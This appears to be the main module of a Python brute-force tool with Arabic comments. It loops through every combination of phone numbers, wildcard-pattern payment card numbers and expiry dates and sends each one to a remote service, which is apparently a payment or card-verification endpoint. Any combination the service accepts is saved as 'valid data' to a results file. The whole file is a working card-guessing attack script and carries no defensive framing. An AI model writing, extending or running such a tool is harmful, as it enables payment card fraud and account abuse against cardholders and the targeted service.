from .request_sender import send_request
from .parser import is_success
from .utils import generate_from_pattern, generate_expiry_date, format_phone, format_card

# الأنماط الافتراضية (يمكن تعديلها)
PHONE_PATTERN = "055******"  # مثال: 055000000 إلى 055999999
CARD_PATTERN = "1234567890123456"  # أو يمكن استخدام نمط مثل "1234****5678"
EXPIRY_PATTERN = "**/**"  # جميع التواريخ من 01/25 إلى 12/30

def test_single_request(phone, card, expiry, debug=True):
    """
    اختبار طلب واحد مع معلومات تفصيلية
    """
    print("=" * 70)
    print("اختبار طلب واحد")
    print("=" * 70)
    print(f"Phone: {phone} -> {format_phone(phone)}")
    print(f"Card: {card} -> {format_card(card)}")
    print(f"Expiry: {expiry}")
    print("=" * 70)
    print()
    
    print("Sending request...")
    response_text, error, response_url = send_request(phone, card, expiry, debug=debug)
    
    if error:
        print(f"Error sending request: {error}")
        return False
    
    print("Response received")
    if response_url:
        print(f"Response URL: {response_url}")
    print()
    
    # التحقق من النجاح مع معلومات تفصيلية
    print("Analyzing response...")
    success = is_success(response_text, debug=debug)
    
    print()
    if success:
        print("=" * 70)
        print(">>> النتيجة: البيانات صحيحة! <<<")
        print("=" * 70)
    else:
        print("=" * 70)
        print(">>> النتيجة: البيانات غير صحيحة <<<")
        print("=" * 70)
    
    return success

def start(phone_pattern=None, card_pattern=None, expiry_pattern=None, debug=False):
    """
    بدء عملية التخمين
    
    Args:
        phone_pattern: نمط رقم الهاتف (مثل "055******")
        card_pattern: نمط رقم البطاقة (مثل "1234****5678")
        expiry_pattern: نمط التاريخ (مثل "**/**" أو "01/*")
        debug: عرض معلومات تفصيلية
    """
    # استخدام الأنماط المحددة أو الافتراضية
    phone_pattern = phone_pattern or PHONE_PATTERN
    card_pattern = card_pattern or CARD_PATTERN
    expiry_pattern = expiry_pattern or EXPIRY_PATTERN
    
    print("=" * 70)
    print("Starting brute force...")
    print("=" * 70)
    print(f"Phone pattern: {phone_pattern}")
    print(f"Card pattern: {card_pattern}")
    print(f"Expiry pattern: {expiry_pattern}")
    print("=" * 70)
    print()
    
    # توليد جميع القيم الممكنة مع رسائل تقدم
    print("Generating combinations...")
    print("  - Generating phone numbers...", end="", flush=True)
    phone_values = list(generate_from_pattern(phone_pattern))
    print(f" Done ({len(phone_values):,} numbers)")
    
    print("  - Generating card numbers...", end="", flush=True)
    card_values = list(generate_from_pattern(card_pattern))
    print(f" Done ({len(card_values):,} numbers)")
    
    print("  - Generating expiry dates...", end="", flush=True)
    expiry_values = list(generate_expiry_date(expiry_pattern))
    print(f" Done ({len(expiry_values):,} dates)")
    
    total_combinations = len(phone_values) * len(card_values) * len(expiry_values)
    print()
    print(f"Total combinations: {total_combinations:,}")
    print(f"   - Phone numbers: {len(phone_values):,}")
    print(f"   - Card numbers: {len(card_values):,}")
    print(f"   - Expiry dates: {len(expiry_values):,}")
    print("=" * 70)
    print()
    
    attempt = 0
    for phone in phone_values:
        for card in card_values:
            for expiry in expiry_values:
                attempt += 1
                phone_display = format_phone(phone)
                card_display = format_card(card)
                print(f"[{attempt}/{total_combinations}] Trying: {phone_display} | {card_display} | {expiry}")
                
                response_text, error, response_url = send_request(phone, card, expiry)
                
                if error:
                    print(f"⚠️ {error}")
                    continue
                
                # استخدام debug فقط للمحاولات الأولى أو عند الطلب
                is_debug = debug and attempt <= 3
                success = is_success(response_text, debug=is_debug)
                
                if success:
                    print()
                    print("=" * 70)
                    print(">>> FOUND VALID DATA! <<<")
                    print("=" * 70)
                    print(f"Phone: {phone} ({phone_display})")
                    print(f"Card: {card} ({card_display})")
                    print(f"Expiry: {expiry}")
                    print("=" * 70)
                    
                    # حفظ النتيجة
                    result = f"Phone: {phone} ({phone_display})\nCard: {card} ({card_display})\nExpiry: {expiry}\n"
                    with open("result.txt", "w", encoding="utf-8") as f:
                        f.write(result)
                    
                    print("تم حفظ النتيجة في result.txt")
                    return
                
                if is_debug:
                    print()
    
    print()
    print("=" * 70)
    print("لم يتم العثور على بيانات صحيحة")
    print("=" * 70)

if __name__ == "__main__":
    start()
